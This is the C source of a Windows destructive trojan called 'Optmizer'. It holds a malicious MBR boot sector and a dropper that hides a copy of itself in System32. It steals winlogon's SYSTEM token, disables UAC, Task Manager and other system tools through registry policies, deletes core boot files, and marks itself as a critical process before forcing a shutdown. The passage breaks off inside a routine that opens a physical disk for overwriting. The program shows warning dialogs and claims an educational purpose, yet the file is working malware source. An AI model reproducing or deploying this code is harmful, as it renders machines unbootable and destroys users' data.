#include "optmizer.h"

const CHAR OptmizerBootloader[512] = {
	0x31, 0xC0, 0x8E, 0xD8, 0x8E, 0xD0, 0xBC, 0x00, 0x7C, 0xB8, 0x00, 0xB8, 0x8E, 0xC0, 0xB4, 0x0F,
0xBE, 0x56, 0x7C, 0xEB, 0x00, 0xAC, 0x08, 0xC0, 0x74, 0x06, 0xB4, 0x0E, 0xCD, 0x10, 0xEB, 0xF5,
0xB4, 0x00, 0xCD, 0x16, 0x31, 0xFF, 0xB4, 0x01, 0xBB, 0x02, 0x00, 0xBE, 0xDB, 0x7C, 0xAC, 0x08,
0xC0, 0x74, 0xF8, 0x26, 0x89, 0x05, 0x01, 0xDF, 0x81, 0xFF, 0xA0, 0x0F, 0x7C, 0xF0, 0xFE, 0xC4,
0x80, 0xFC, 0xFF, 0x75, 0x04, 0xB4, 0x01, 0xE2, 0xE5, 0x83, 0xC3, 0x02, 0x83, 0xFB, 0x0C, 0x75,
0x03, 0xBB, 0x02, 0x00, 0xEB, 0xD8, 0x4C, 0x6F, 0x6F, 0x6B, 0x73, 0x20, 0x6C, 0x69, 0x6B, 0x65,
0x20, 0x79, 0x6F, 0x75, 0x20, 0x63, 0x61, 0x6E, 0x20, 0x6E, 0x6F, 0x20, 0x6C, 0x6F, 0x6E, 0x67,
0x65, 0x72, 0x20, 0x62, 0x6F, 0x6F, 0x74, 0x20, 0x69, 0x6E, 0x74, 0x6F, 0x20, 0x57, 0x69, 0x6E,
0x64, 0x6F, 0x77, 0x73, 0x20, 0x6E, 0x6F, 0x72, 0x6D, 0x61, 0x6C, 0x6C, 0x79, 0x2C, 0x20, 0x61,
0x73, 0x20, 0x79, 0x6F, 0x75, 0x72, 0x20, 0x62, 0x6F, 0x6F, 0x74, 0x20, 0x73, 0x65, 0x63, 0x74,
0x6F, 0x72, 0x20, 0x77, 0x61, 0x73, 0x20, 0x4F, 0x70, 0x74, 0x6D, 0x69, 0x7A, 0x65, 0x64, 0xE7,
0x85, 0x99, 0xE9, 0x9C, 0xA7, 0x21, 0x0D, 0x0A, 0x0D, 0x0A, 0x50, 0x72, 0x65, 0x73, 0x73, 0x20,
0x61, 0x6E, 0x79, 0x20, 0x6B, 0x65, 0x79, 0x20, 0x74, 0x6F, 0x20, 0x63, 0x6F, 0x6E, 0x74, 0x69,
0x6E, 0x75, 0x65, 0x20, 0x2E, 0x20, 0x2E, 0x20, 0x2E, 0x20, 0x00, 0x54, 0x68, 0x69, 0x73, 0x20,
0x73, 0x79, 0x73, 0x74, 0x65, 0x6D, 0x20, 0x68, 0x61, 0x73, 0x20, 0x62, 0x65, 0x65, 0x6E, 0x20,
0x4F, 0x70, 0x74, 0x6D, 0x69, 0x7A, 0x65, 0x64, 0xE7, 0x85, 0x99, 0xE9, 0x9C, 0xA7, 0x00, 0x80,
0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80,
0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80,
0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80,
0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80,
0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80,
0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80,
0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80,
0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80,
0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80,
0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80,
0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80,
0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80,
0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80,
0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80,
0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80,
0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x55, 0xAA
};

BOOL 
SetPrivilege(
    _In_ HANDLE hToken,          // access token handle
    _In_ LPCTSTR lpszPrivilege,  // name of privilege to enable/disable
    _In_ BOOL bEnablePrivilege   // to enable or disable privilege
)
{
    TOKEN_PRIVILEGES tp;
    LUID luid;

    if (!LookupPrivilegeValue(
        NULL,            // lookup privilege on local system
        lpszPrivilege,   // privilege to lookup 
        &luid))        // receives LUID of privilege
    {
        return FALSE;
    }

    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    if (bEnablePrivilege)
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    else
        tp.Privileges[0].Attributes = 0;

    // Enable the privilege or disable all privileges.

    if (!AdjustTokenPrivileges(
        hToken,
        FALSE,
        &tp,
        sizeof(TOKEN_PRIVILEGES),
        (PTOKEN_PRIVILEGES)NULL,
        (PDWORD)NULL))
    {
        MessageBoxW(NULL, L"This is interesting, I can't adjust my token privileges!\0this is in microsoft docs bro", L"Optmizer", MB_ICONERROR | MB_OK);
        return FALSE;
    }

    if (GetLastError() == ERROR_NOT_ALL_ASSIGNED)

    {
        return FALSE;
    }

    return TRUE;
}

BOOL 
TakeOwnership(
    _In_ LPTSTR lpszOwnFile
)
{
    BOOL bRetval = FALSE;

    HANDLE hToken = NULL;
    PSID pSIDAdmin = NULL;
    PSID pSIDEveryone = NULL;
    PACL pACL = NULL;
    SID_IDENTIFIER_AUTHORITY SIDAuthWorld =
        SECURITY_WORLD_SID_AUTHORITY;
    SID_IDENTIFIER_AUTHORITY SIDAuthNT = SECURITY_NT_AUTHORITY;
    INT NUM_ACES = 2;
    EXPLICIT_ACCESS ea[2];
    DWORD dwRes;

    // Specify the DACL to use.
    // Create a SID for the Everyone group.
    if (!AllocateAndInitializeSid(&SIDAuthWorld, 1,
        SECURITY_WORLD_RID,
        0,
        0, 0, 0, 0, 0, 0,
        &pSIDEveryone))
    {
        goto Cleanup;
    }

    // Create a SID for the BUILTIN\Administrators group.
    if (!AllocateAndInitializeSid(&SIDAuthNT, 2,
        SECURITY_BUILTIN_DOMAIN_RID,
        DOMAIN_ALIAS_RID_ADMINS,
        0, 0, 0, 0, 0, 0,
        &pSIDAdmin))
    {
        goto Cleanup;
    }

    ZeroMemory(&ea, NUM_ACES * sizeof(EXPLICIT_ACCESS));

    // Set read access for Everyone.
    ea[0].grfAccessPermissions = GENERIC_READ;
    ea[0].grfAccessMode = SET_ACCESS;
    ea[0].grfInheritance = NO_INHERITANCE;
    ea[0].Trustee.TrusteeForm = TRUSTEE_IS_SID;
    ea[0].Trustee.TrusteeType = TRUSTEE_IS_WELL_KNOWN_GROUP;
    ea[0].Trustee.ptstrName = (LPTSTR)pSIDEveryone;

    // Set full control for Administrators.
    ea[1].grfAccessPermissions = GENERIC_ALL;
    ea[1].grfAccessMode = SET_ACCESS;
    ea[1].grfInheritance = NO_INHERITANCE;
    ea[1].Trustee.TrusteeForm = TRUSTEE_IS_SID;
    ea[1].Trustee.TrusteeType = TRUSTEE_IS_GROUP;
    ea[1].Trustee.ptstrName = (LPTSTR)pSIDAdmin;

    if (ERROR_SUCCESS != SetEntriesInAcl(NUM_ACES,
        ea,
        NULL,
        &pACL))
    {
        goto Cleanup;
    }

    // Try to modify the object's DACL.
    dwRes = SetNamedSecurityInfo(
        lpszOwnFile,                 // name of the object
        SE_FILE_OBJECT,              // type of object
        DACL_SECURITY_INFORMATION,   // change only the object's DACL
        NULL, NULL,                  // do not change owner or group
        pACL,                        // DACL specified
        NULL);                       // do not change SACL

    if (ERROR_SUCCESS == dwRes)
    {
        bRetval = TRUE;
        // No more processing needed.
        goto Cleanup;
    }
    if (dwRes != ERROR_ACCESS_DENIED)
    {
        goto Cleanup;
    }

    // If the preceding call failed because access was denied, 
    // enable the SE_TAKE_OWNERSHIP_NAME privilege, create a SID for 
    // the Administrators group, take ownership of the object, and 
    // disable the privilege. Then try again to set the object's DACL.

    // Open a handle to the access token for the calling process.
    if (!OpenProcessToken(GetCurrentProcess(),
        TOKEN_ADJUST_PRIVILEGES,
        &hToken))
    {
        goto Cleanup;
    }

    // Enable the SE_TAKE_OWNERSHIP_NAME privilege.
    if (!SetPrivilege(hToken, SE_TAKE_OWNERSHIP_NAME, TRUE))
    {
        goto Cleanup;
    }

    // Set the owner in the object's security descriptor.
    dwRes = SetNamedSecurityInfo(
        lpszOwnFile,                 // name of the object
        SE_FILE_OBJECT,              // type of object
        OWNER_SECURITY_INFORMATION,  // change only the object's owner
        pSIDAdmin,                   // SID of Administrator group
        NULL,
        NULL,
        NULL);

    if (dwRes != ERROR_SUCCESS)
    {
        goto Cleanup;
    }

    // Disable the SE_TAKE_OWNERSHIP_NAME privilege.
    if (!SetPrivilege(hToken, SE_TAKE_OWNERSHIP_NAME, FALSE))
    {
        goto Cleanup;
    }

    // Try again to modify the object's DACL,
    // now that we are the owner.
    dwRes = SetNamedSecurityInfo(
        lpszOwnFile,                 // name of the object
        SE_FILE_OBJECT,              // type of object
        DACL_SECURITY_INFORMATION,   // change only the object's DACL
        NULL, NULL,                  // do not change owner or group
        pACL,                        // DACL specified
        NULL);                       // do not change SACL

    if (dwRes == ERROR_SUCCESS)
    {
        bRetval = TRUE;
    }
    else
    {
    }

Cleanup:

    if (pSIDAdmin)
        FreeSid(pSIDAdmin);

    if (pSIDEveryone)
        FreeSid(pSIDEveryone);

    if (pACL)
        LocalFree(pACL);

    if (hToken)
        CloseHandle(hToken);

    return bRetval;

}

DWORD 
WINAPI
GetProcessIdByName(
    _In_ LPCWSTR lProcessName
) 
{
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) return 0;

    PROCESSENTRY32W pe32 = { 0 };
    pe32.dwSize = sizeof(PROCESSENTRY32W);

    DWORD dwPid = 0;
    if (Process32FirstW(hSnapshot, &pe32)) 
    {
        do 
        {
            if (_wcsicmp(pe32.szExeFile, lProcessName) == 0) 
            {
                dwPid = pe32.th32ProcessID;
                break;
            }
        } 
        while (Process32NextW(hSnapshot, &pe32));
    }

    CloseHandle(hSnapshot);
    return dwPid;
}

BOOL WINAPI StealWinlogonToken(HANDLE* phToken) {
    if (!phToken) return FALSE;
    *phToken = NULL;

    HANDLE hToken;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &hToken)) 
    {
        return FALSE;
    }
    if (!SetPrivilege(hToken, SE_DEBUG_NAME, 1)) 
    {
        return FALSE;
    }

    DWORD targetPid = GetProcessIdByName(L"winlogon.exe");

    HANDLE hWinlogon = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, targetPid);
    HANDLE hSystemToken = NULL;
    if (!OpenProcessToken(hWinlogon, TOKEN_DUPLICATE | TOKEN_QUERY, &hSystemToken)) 
    {
        MessageBoxW(NULL, L"Can't open winlogon.exe's token.", L"Optmizer", MB_OK | MB_ICONERROR);
        CloseHandle(hWinlogon);
        return FALSE;
    }

    HANDLE hDupToken = NULL;
    if (!DuplicateTokenEx(
        hSystemToken,
        MAXIMUM_ALLOWED,
        NULL,
        SecurityImpersonation,
        TokenPrimary,
        &hDupToken)) 
    {
        MessageBoxW(NULL, L"Can't duplicate winlogon.exe's token.", L"Optmizer", MB_OK | MB_ICONERROR);
        CloseHandle(hSystemToken);
        CloseHandle(hWinlogon);
        return FALSE;
    }

    *phToken = hDupToken;
    return TRUE;
}

BOOL 
WINAPI 
ExecuteDropper(VOID) 
{
    WCHAR szPath[MAX_PATH] = { 0 };
    WCHAR szNewPath[MAX_PATH] = { 0 };

    STARTUPINFO si = { 0 };
    si.cb = sizeof(STARTUPINFO);
    si.lpDesktop = L"winsta0\\default";

    PROCESS_INFORMATION pi;
    DWORD dwUnnamed;
    HANDLE hFile;
    BOOL bSuccess;
    HANDLE hHeap;

    DWORD dwErrorCode;
    wchar_t* errorMessageBuffer;

    GetModuleFileNameW(NULL, szPath, MAX_PATH);

start:

    GetSystemDirectoryW(szNewPath, MAX_PATH);

    if (wcsncmp(szPath, szNewPath, wcslen(szNewPath)))
    {

        wcscat_s(szNewPath, MAX_PATH, L"\\");

        hHeap = GetProcessHeap();
        LPCWSTR szFileName = GenerateRandomString(16, CJK_ONLY, FALSE);

        wcscat_s(szNewPath, MAX_PATH, szFileName);
        wcscat_s(szNewPath, MAX_PATH, L".txt");

        hFile = CreateFileW(szNewPath, GENERIC_WRITE, FILE_SHARE_DELETE, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM, NULL);

        if (hFile == INVALID_HANDLE_VALUE)
        {
            RtlZeroMemory(szNewPath, MAX_PATH);
            goto start;
        }

        bSuccess = WriteFile(hFile, szPath, MAX_PATH * sizeof(WCHAR), &dwUnnamed, NULL);

        if (!bSuccess)
        {
            MessageBoxW(NULL, L"Can't record where I got executed from. You doing something perhaps?", L"Optmizer", MB_ICONERROR | MB_OK);
            ExitProcess(0);
            return FALSE;
        }

        CloseHandle(hFile);

        GetSystemDirectoryW(szNewPath, MAX_PATH);
        wcscat_s(szNewPath, MAX_PATH, L"\\");
        wcscat_s(szNewPath, MAX_PATH, szFileName);
        wcscat_s(szNewPath, MAX_PATH, L".exe");

        bSuccess = CopyFileW(szPath, szNewPath, FALSE);

        if (!bSuccess)
        {
            MessageBoxW(NULL, L"Can't copy myself. Damn it, you win this time.", L"Optmizer", MB_ICONERROR | MB_OK);
            ExitProcess(0);
            return FALSE;
        }

        bSuccess = SetFileAttributesW(szNewPath, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);

        if (!bSuccess)
        {
            MessageBoxW(NULL, L"Can't hide the dropper. You doing something perhaps?", L"Optmizer", MB_ICONERROR | MB_OK);
            ExitProcess(0);
            return FALSE;
        }

        si.cb = sizeof(si);

        WINVERSION winVer;

        if (GetWindowsVersion(&winVer) && winVer.dwMajorVersion < 6) // cannot get this to work on windows xp so we have to use the lazy solution
        {
            CreateProcessW(szNewPath, 0, 0, 0, 0, DETACHED_PROCESS, 0, 0, &si, &pi);
        }
        else
        {
            HANDLE hWinlogonToken;
            if (!StealWinlogonToken(&hWinlogonToken))
            {
                MessageBoxW(NULL, L"Can't steal winlogon.exe's token. Damn it, you win this time.", L"Optmizer", MB_ICONERROR | MB_OK);
                ExitProcess(0);
                return FALSE;
            }

            HMODULE hAdvApi32 = LoadLibraryW(L"advapi32.dll");
            if (!hAdvApi32)
            {
                MessageBoxW(NULL, L"how do you not have advapi32.dll bro", L"Optmizer", MB_ICONERROR | MB_OK);
                ExitProcess(0);
                return FALSE;
            }

            pfnCreateProcessWithTokenW pCreateProcessWithTokenW = (pfnCreateProcessWithTokenW)GetProcAddress(hAdvApi32, "CreateProcessWithTokenW");
            if (!pCreateProcessWithTokenW)
            {
                dwErrorCode = GetLastError();
                swprintf_s((wchar_t *const)&errorMessageBuffer, 250, L"Can't find CreateProcessWithTokenW. (Error Code %d)", dwErrorCode);
                MessageBoxW(NULL, errorMessageBuffer, L"Optmizer", MB_ICONERROR | MB_OK | MB_SERVICE_NOTIFICATION);
                ExitProcess(0);
                return FALSE;
            }

            if (!pCreateProcessWithTokenW(
                hWinlogonToken,
                LOGON_WITH_PROFILE,
                szNewPath,
                NULL, 0, NULL, NULL,
                &si, &pi)
                )
            {
                dwErrorCode = GetLastError();
                swprintf_s((wchar_t* const)&errorMessageBuffer, 250, L"CreateProcessWithTokenW failed. (Error Code %d)", dwErrorCode);
                MessageBoxW(NULL, errorMessageBuffer, L"Optmizer", MB_ICONERROR | MB_OK | MB_SERVICE_NOTIFICATION);
                ExitProcess(0);
                return FALSE;
            }
        }

        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        HeapFree(hHeap, 0, (LPVOID)szFileName);

        ExitProcess(0);

        return FALSE;
    }
    else
    {
        GetModuleFileNameW(NULL, szPath, MAX_PATH);
        *wcsrchr(szPath, L'.') = 0;
        wcscat_s(szPath, MAX_PATH, L".txt");

        hFile = CreateFileW(szPath, GENERIC_READ, FILE_SHARE_DELETE, NULL, OPEN_EXISTING, 0, NULL);

        if (hFile == INVALID_HANDLE_VALUE)
        {
            dwErrorCode = GetLastError();
            swprintf_s((wchar_t* const)&errorMessageBuffer, 250, L"Can't find where I was originally executed from. Are you trying to execute this from System32 right off the bat? (Error Code %d)", dwErrorCode);
            MessageBoxW(NULL, errorMessageBuffer, L"Optmizer", MB_ICONERROR | MB_OK);
            ExitProcess(0);
            return FALSE;
        }

        bSuccess = ReadFile(hFile, szNewPath, MAX_PATH, &dwUnnamed, NULL);

        if (!bSuccess)
        {
            dwErrorCode = GetLastError();
            swprintf_s((wchar_t* const)&errorMessageBuffer, 250, L"Can't read where I was originally executed from. Are you trying to execute this from System32 right off the bat? (Error Code %d)", dwErrorCode);
            MessageBoxW(NULL, errorMessageBuffer, L"Optmizer", MB_ICONERROR | MB_OK);
            ExitProcess(0);
            return FALSE;
        }

        CloseHandle(hFile);

        bSuccess = DeleteFileW(szPath);

        if (!bSuccess)
        {
            dwErrorCode = GetLastError();
            swprintf_s((wchar_t* const)&errorMessageBuffer, 250, L"Can't delete the record of where I got executed from. Are you running this from System32 right off the bat? (Error Code %d)", dwErrorCode);
            MessageBoxW(NULL, errorMessageBuffer, L"Optmizer", MB_ICONERROR | MB_OK);
            ExitProcess(0);
            return FALSE;
        }

        Sleep(250); //for some reason this is required to make the dropper work on windows xp

        bSuccess = DeleteFileW(szNewPath);

        if (!bSuccess)
        {
            dwErrorCode = GetLastError();
            swprintf_s((wchar_t* const)&errorMessageBuffer, 250, L"Can't delete the original executable. Either you are running this from System32 right off the bat or I don't have permissions! Try running again. (Error Code %d)", dwErrorCode);
            MessageBoxW(NULL, errorMessageBuffer, L"EternalRGB - Fatal Error", MB_ICONERROR | MB_OK);
            ExitProcess(0);
            return FALSE;
        }

        if (MessageBoxW(NULL, L"WARNING!\n\n\
You are about to execute the Optmizer trojan, \
which has full capacity to render your device unusable and unbootable!\n\
You can still exit and prevent this malware from execution by pressing the \
\"No\" button below, as no damage to the operating system has been done so far.\n\n\
The creator has never intended Optmizer to be used for malicious reasons \
and is not responsible for any software or hardware damages caused, \
meaning this is supposed to be run in a virtual machine that has been shapshotted before execution, \
and only for educational or entertainment purposes!\n\n\
With that being said, do you acknowledge the risks and still want to to run Optmizer?", 
            L"Optmizer - Malware Warning!", 
            MB_ICONWARNING | MB_YESNO) 
            != IDYES
            )
            return FALSE;
        if (MessageBoxW(NULL, 
            L"FINAL WARNING!!!\n\n\
This is your last chance to deny Optmizer's execution.\n\n\
By clicking \"Yes\", you understand that this system will never boot again and \
that your data will be lost.\n\n\
You can still press \"No\" while you can, and there is no turning back after pressing \"Yes\". \
Remember that the creator of this malware is not responsible for any inflicted damages.\n\n\n\
ARE YOU ABSOLUTELY SURE YOU WANT TO RUN THIS MALWARE? YOU HAVE BEEN WARNED OF THE POTENTIAL CONSEQUENCES.", 
            L"Optmizer - FINAL WARNING!", 
            MB_ICONWARNING | MB_YESNO) 
            != IDYES
            )
            return FALSE;
    }

    return TRUE;
}

VOID 
WINAPI 
SetRegRestriction(VOID) 
{
    HKEY hKey;

    DWORD dwTrue = 1;
    DWORD dwFalse = 0;

    DWORD dwC = 2;

    BYTE* bDataTRUE = (BYTE*)&dwTrue;
    BYTE* bDataFALSE = (BYTE*)&dwFalse;

    BYTE* bCDriveData = (BYTE*)&dwC;

    LPCWSTR lPoliciesSystem[] =
    {
        L"DisableRegistryTools",
        L"DisableTaskMgr",
        L"DisableLockWorkstation",
        L"DisableChangePassword",
        L"HideFastUserSwitching",
        L"NoDispCPL",
        L"ConnectHomeDirToRoot",
        L"NoDispBackgroundPage",
        L"NoDispAppearancePage",
        L"NoVisualStyleChoice",
        L"NoColorChoice"
    };

    LPCWSTR lPoliciesExplorer[] =
    {
        L"NoControlPanel", L"NoFolderOptions", L"NoDFSTab", L"NoThemesTab", L"NoAddPrinter", L"NoDeletePrinter", L"NoChangeAnimation", L"NoChangeKeyboardNavigationIndicators", L"NoPreviewPane",
        L"NoRun", L"NoFind", L"NoClose", L"NoLogoff", L"NoSetTaskbar", L"NoSetFolders", L"NoTrayContextMenu", L"NoViewContextMenu", L"NoChangeStartMenu", L"NoCommonGroups", L"ClassicShell", 
        L"ForceStartMenuLogOff", L"StartMenuLogOff", L"NoSMHelp", L"NoStartMenuMorePrograms", L"NoSMMyDocs", L"NoSMMyPictures", L"NoStartMenuMyMusic", L"NoRecentDocsHistory", L"NoRecentDocsMenu", 
        L"NoInstrumentation", L"NoSaveSettings", L"NoMovingBands", L"NoCloseDragDropBands", L"NoActiveDesktop"
    };

    RegCreateKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", 0, NULL, 0, KEY_WRITE | KEY_WOW64_32KEY, NULL, &hKey, NULL);
    RegSetValueExW(hKey, L"EnableLUA", 0, REG_DWORD, bDataFALSE, sizeof(DWORD));

    RegCreateKeyExW(HKEY_CURRENT_USER, L"Software\\Policies\\Microsoft\\Windows\\System", 0, NULL, 0, KEY_WRITE | KEY_WOW64_32KEY, NULL, &hKey, NULL);
    RegSetValueExW(hKey, L"DisableCMD", 0, REG_DWORD, bDataTRUE, sizeof(DWORD));

    RegCreateKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\NonEnum", 0, 0, REG_OPTION_NON_VOLATILE, KEY_ALL_ACCESS | KEY_WOW64_64KEY, 0, &hKey, 0);
    RegSetValueExW(hKey, L"{20D04FE0-3AEA-1069-A2D8-08002B30309D}", 0, REG_DWORD, bDataTRUE, sizeof(DWORD));


    RegCreateKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", 0, NULL, 0, KEY_WRITE | KEY_WOW64_32KEY, NULL, &hKey, NULL);
    for (INT i = 0; i < ARRAYSIZE(lPoliciesSystem); i++) {
        RegSetValueExW(hKey, lPoliciesSystem[i], 0, REG_DWORD, bDataTRUE, sizeof(DWORD));
    }

    RegCreateKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer", 0, 0, REG_OPTION_NON_VOLATILE, KEY_ALL_ACCESS | KEY_WOW64_64KEY, 0, &hKey, 0);
    for (INT i = 0; i < ARRAYSIZE(lPoliciesExplorer); i++) {
        RegSetValueExW(hKey, lPoliciesExplorer[i], 0, REG_DWORD, bDataTRUE, sizeof(DWORD));
    }

    RegSetValueExW(hKey, L"NoDrives", 0, REG_DWORD, bCDriveData, sizeof(DWORD));
    RegSetValueExW(hKey, L"NoViewOnDrive", 0, REG_DWORD, bCDriveData, sizeof(DWORD));
    
}

VOID
WINAPI
DeleteSystemFiles(VOID)
{
    LPCWSTR lTargetFiles[] = 
    {
        L"C:\\Windows\\System32\\Boot\\winload.efi",
        L"C:\\Windows\\System32\\Boot\\winload.exe",
        L"C:\\Windows\\System32\\Boot\\winresume.efi",
        L"C:\\Windows\\System32\\Boot\\winresume.exe",
        L"C:\\Windows\\System32\\LogonUI.exe",
        L"C:\\Windows\\System32\\winload.exe",
        L"C:\\Windows\\System32\\winresume.exe",
        L"C:\\Windows\\System32\\ntoskrnl.exe",
        L"C:\\Windows\\System32\\hal.dll",
        L"C:\\Windows\\System32\\bootres.dll",
        L"C:\\Windows\\System32\\ExplorerFrame.dll",
        L"C:\\Windows\\System32\\msi.dll",
        L"C:\\Windows\\System32\\opengl32.dll",
        L"C:\\Windows\\System32\\wow64.dll"
    };

    for (INT i = 0; i < ARRAYSIZE(lTargetFiles); i++) 
    {
        TakeOwnership(lTargetFiles[i]);
        DeleteFileW(lTargetFiles[i]);
    }
}

VOID 
WINAPI
SetCriticalProcess(VOID) 
{
    NTSTATUS(NTAPI * RtlAdjustPrivilege)(ULONG ulPrivilege, BOOLEAN bEnable, BOOLEAN bCurrentThread, PBOOLEAN pbEnabled);
    NTSTATUS(NTAPI * RtlSetProcessIsCritical)(BOOLEAN bNew, PBOOLEAN pbOld, BOOLEAN bNeedScb);
    NTSTATUS(NTAPI * RtlSetThreadIsCritical)(BOOLEAN bNew, PBOOLEAN pbOld, BOOLEAN bNeedScb);

    NTSTATUS ntReturnValue;
    ULONG ulBreakOnTermination;
    BOOLEAN bUnused;
    HMODULE hNtDll;

    hNtDll = LoadLibraryW(L"ntdll.dll");

    RtlAdjustPrivilege = (PVOID)GetProcAddress(hNtDll, "RtlAdjustPrivilege");
    RtlSetProcessIsCritical = (PVOID)GetProcAddress(hNtDll, "RtlSetProcessIsCritical");
    RtlSetThreadIsCritical = (PVOID)GetProcAddress(hNtDll, "RtlSetProcessIsCritical");

    ntReturnValue = RtlAdjustPrivilege(20 /* SeDebugPrivilege */, TRUE, FALSE, &bUnused);

    if (ntReturnValue)
    {
        MessageBoxW(NULL, L"Can't acquire SeDebugPrivilege. How's the Native API doing?", L"Optmizer", MB_OK | MB_ICONERROR);
    }

    if (RtlSetProcessIsCritical || RtlSetThreadIsCritical) 
    {
        ulBreakOnTermination = 1;
        ntReturnValue = RtlSetProcessIsCritical(TRUE, NULL, FALSE);
        if (ntReturnValue) 
        {
            MessageBoxW(NULL, L"Can't set myself as critical. How's the Native API doing?", L"Optmizer", MB_OK | MB_ICONERROR);
        }
        ntReturnValue = RtlSetThreadIsCritical(TRUE, NULL, FALSE);
        if (ntReturnValue)
        {
            MessageBoxW(NULL, L"Can't set my thread as critical. How's the Native API doing?", L"Optmizer", MB_OK | MB_ICONERROR);
        }
    }
}

VOID 
WINAPI 
ForceShutdownSystem(VOID) 
{
    NTSTATUS(NTAPI * RtlAdjustPrivilege)(ULONG ulPrivilege, BOOLEAN bEnable, BOOLEAN bCurrentThread, PBOOLEAN pbEnabled);
    NTSTATUS(NTAPI * NtShutdownSystem)(_In_ SHUTDOWN_ACTION Action);
    NTSTATUS(NTAPI * NtSetSystemPowerState)(_In_ POWER_ACTION SystemAction, _In_ SYSTEM_POWER_STATE MinSystemState, _In_ ULONG Flags);
    
    BOOL bSuccess;
    NTSTATUS ntReturnValue;
    HMODULE hNtDll;
    BOOLEAN bUnused;

    hNtDll = LoadLibraryW(L"ntdll.dll");
    RtlAdjustPrivilege = (PVOID)GetProcAddress(hNtDll, "RtlAdjustPrivilege");
    NtSetSystemPowerState = (PVOID)GetProcAddress(hNtDll, "NtSetSystemPowerState");
    NtShutdownSystem = (PVOID)GetProcAddress(hNtDll, "NtShutdownSystem");

    ntReturnValue = RtlAdjustPrivilege(19 /* SeShutdownPrivilege */, TRUE, FALSE, &bUnused);

    if (ntReturnValue)
    {
        MessageBoxW(NULL, L"Can't acquire SeShutdownPrivilege. How's the Native API doing?", L"Optmizer", MB_OK | MB_ICONERROR);
    }

    if (NtShutdownSystem && NtSetSystemPowerState) 
    {
        ntReturnValue = NtSetSystemPowerState(PowerActionShutdownOff, PowerSystemShutdown, POWER_ACTION_CRITICAL);
        if (ntReturnValue)
        {
            MessageBoxW(NULL, L"Can't set system power state. How's the Native API doing?", L"Optmizer", MB_OK | MB_ICONERROR);
        }
        ntReturnValue = NtShutdownSystem(ShutdownPowerOff);
        if (ntReturnValue)
        {
            MessageBoxW(NULL, L"Can't shut the system down. How's the Native API doing?", L"Optmizer", MB_OK | MB_ICONERROR);
        }
    }
    bSuccess = ExitWindowsEx(EWX_POWEROFF, SHTDN_REASON_MAJOR_HARDWARE | SHTDN_REASON_MINOR_POWER_SUPPLY);
    if (!bSuccess)
    {
        MessageBoxW(NULL, L"Still can't shut the system down. How's ExitWindowsEx doing?", L"Optmizer", MB_OK | MB_ICONERROR);
    }
}

BOOL 
WINAPI
OverwriteDisk(
    _In_ LPCWSTR lpszPhysicalDisk
) 
{
    SIZE_T szSectorSize = 512;

    HANDLE hDisk = CreateFileW(
        lpszPhysicalDisk,
        GENERIC_READ | GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        NULL,
        OPEN_EXISTING,
        FILE_FLAG_NO_BUFFERING | FILE_FLAG_WRITE_THROUGH,
        NULL
    );

    if (hDisk == INVALID_HANDLE_VALUE) {
        WCHAR wcErrMsg[100];
        swprintf_s((wchar_t* const)&wcErrMsg, 100, L"I somehow can't open physical disk %s. Is the drive locked or something?", lpszPhysicalDisk);
